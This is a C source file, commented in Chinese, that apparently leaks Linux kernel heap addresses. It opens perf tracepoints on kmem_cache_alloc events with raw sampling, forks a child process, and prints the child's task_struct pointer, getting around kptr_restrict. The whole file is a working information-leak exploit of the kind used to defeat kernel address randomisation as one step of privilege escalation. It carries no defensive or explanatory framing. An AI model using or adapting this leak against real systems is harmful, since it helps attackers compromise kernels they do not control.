/* perf_leak.c — 用 perf tracepoint 原始样本泄漏内核堆地址。
 *
 * kmem_cache_alloc / kmem_cache_alloc_node 的 tracepoint 记录里带 ptr 和
 * bytes_req；perf 的 PERF_SAMPLE_RAW 直接拷原始结构，不经过 kptr_restrict
 * 的 %p 过滤。fork() 在父任务上下文里分配子任务的 task_struct（bytes_req =
 * slabinfo 里的 task_struct 对象大小 5056），因此能直接拿到子任务地址。
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

static int perf_open(struct perf_event_attr *a, pid_t pid, int cpu, int g,
                     unsigned long f) {
  return (int)syscall(__NR_perf_event_open, a, pid, cpu, g, f);
}

static long now_ns(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return ts.tv_sec * 1000000000L + ts.tv_nsec;
}

static uint64_t read_id(const char *path) {
  char buf[32] = {0};
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) return 0;
  return strtoull(buf, NULL, 10);
}

struct ev {
  int fd;
  struct perf_event_mmap_page *meta;
  char *data;
  size_t data_size;
};

static int ev_open(struct ev *e, uint64_t id) {
  struct perf_event_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.type = PERF_TYPE_TRACEPOINT;
  attr.config = id;
  attr.sample_period = 1;
  attr.sample_type = PERF_SAMPLE_TID | PERF_SAMPLE_TIME | PERF_SAMPLE_RAW;
  attr.wakeup_events = 1;
  attr.disabled = 0;
  e->fd = perf_open(&attr, 0, -1, -1, 0);
  if (e->fd < 0) {
    fprintf(stderr, "perf_open id=%llu errno=%d\n", (unsigned long long)id,
            errno);
    return -1;
  }
  long page = sysconf(_SC_PAGESIZE);
  size_t len = (size_t)(1 + 8) * (size_t)page;
  void *base = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, e->fd, 0);
  if (base == MAP_FAILED) return -1;
  e->meta = (struct perf_event_mmap_page *)base;
  e->data = (char *)base + page;
  e->data_size = len - (size_t)page;
  ioctl(e->fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(e->fd, PERF_EVENT_IOC_ENABLE, 0);
  return 0;
}

static void ev_drain(struct ev *e, const char *tag) {
  __sync_synchronize();
  uint64_t head = e->meta->data_head;
  uint64_t tail = e->meta->data_tail;
  size_t used = (size_t)(head - tail);
  if (used > e->data_size) used = e->data_size;
  size_t off = 0;
  while (off + sizeof(struct perf_event_header) <= used) {
    struct perf_event_header *h =
        (struct perf_event_header *)(e->data + ((tail + off) % e->data_size));
    if (h->size < sizeof(*h) || off + h->size > used) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      char *p = (char *)h + sizeof(*h);
      char *hend = (char *)h + h->size;
      uint64_t t = 0;
      uint32_t sz = 0;
      if (p + 8 <= hend) { p += 8; }              /* pid,tid */
      if (p + 8 <= hend) { memcpy(&t, p, 8); p += 8; }
      if (p + 4 <= hend) { memcpy(&sz, p, 4); p += 4; }
      if (p + sz <= hend && sz >= 48) {
        uint64_t call_site, ptr, req, alloc;
        uint32_t gfp;
        memcpy(&call_site, p + 8, 8);
        memcpy(&ptr, p + 16, 8);
        memcpy(&req, p + 24, 8);
        memcpy(&alloc, p + 32, 8);
        memcpy(&gfp, p + 40, 4);
        if (req >= 0x1000 && req <= 0x2000)
          printf("%s T=%llu req=0x%llx alloc=0x%llx ptr=0x%016llx\n", tag,
                 (unsigned long long)t, (unsigned long long)req,
                 (unsigned long long)alloc, (unsigned long long)ptr);
      }
    }
    off += h->size;
  }
  e->meta->data_tail = tail + off;
}

int main(void) {
  uint64_t id1 = read_id("/sys/kernel/tracing/events/kmem/kmem_cache_alloc/id");
  uint64_t id2 =
      read_id("/sys/kernel/tracing/events/kmem/kmem_cache_alloc_node/id");
  printf("ids: %llu %llu\n", (unsigned long long)id1, (unsigned long long)id2);
  struct ev e1, e2;
  memset(&e1, 0, sizeof(e1));
  memset(&e2, 0, sizeof(e2));
  if (id1 && ev_open(&e1, id1) != 0) return 1;
  if (id2 && ev_open(&e2, id2) != 0) return 1;
  usleep(20000);

  printf("forking...\n");
  fflush(stdout);
  pid_t child = fork();
  if (child == 0) {
    for (;;) pause();
    _exit(0);
  }
  if (child < 0) {
    printf("fork errno=%d\n", errno);
    return 1;
  }
  long end = now_ns() + 200000000L;
  while (now_ns() < end) {
    if (id1) ev_drain(&e1, "alloc");
    if (id2) ev_drain(&e2, "node ");
    usleep(5000);
  }
  printf("child pid=%d\n", child);
  kill(child, SIGKILL);
  waitpid(child, NULL, 0);
  return 0;
}
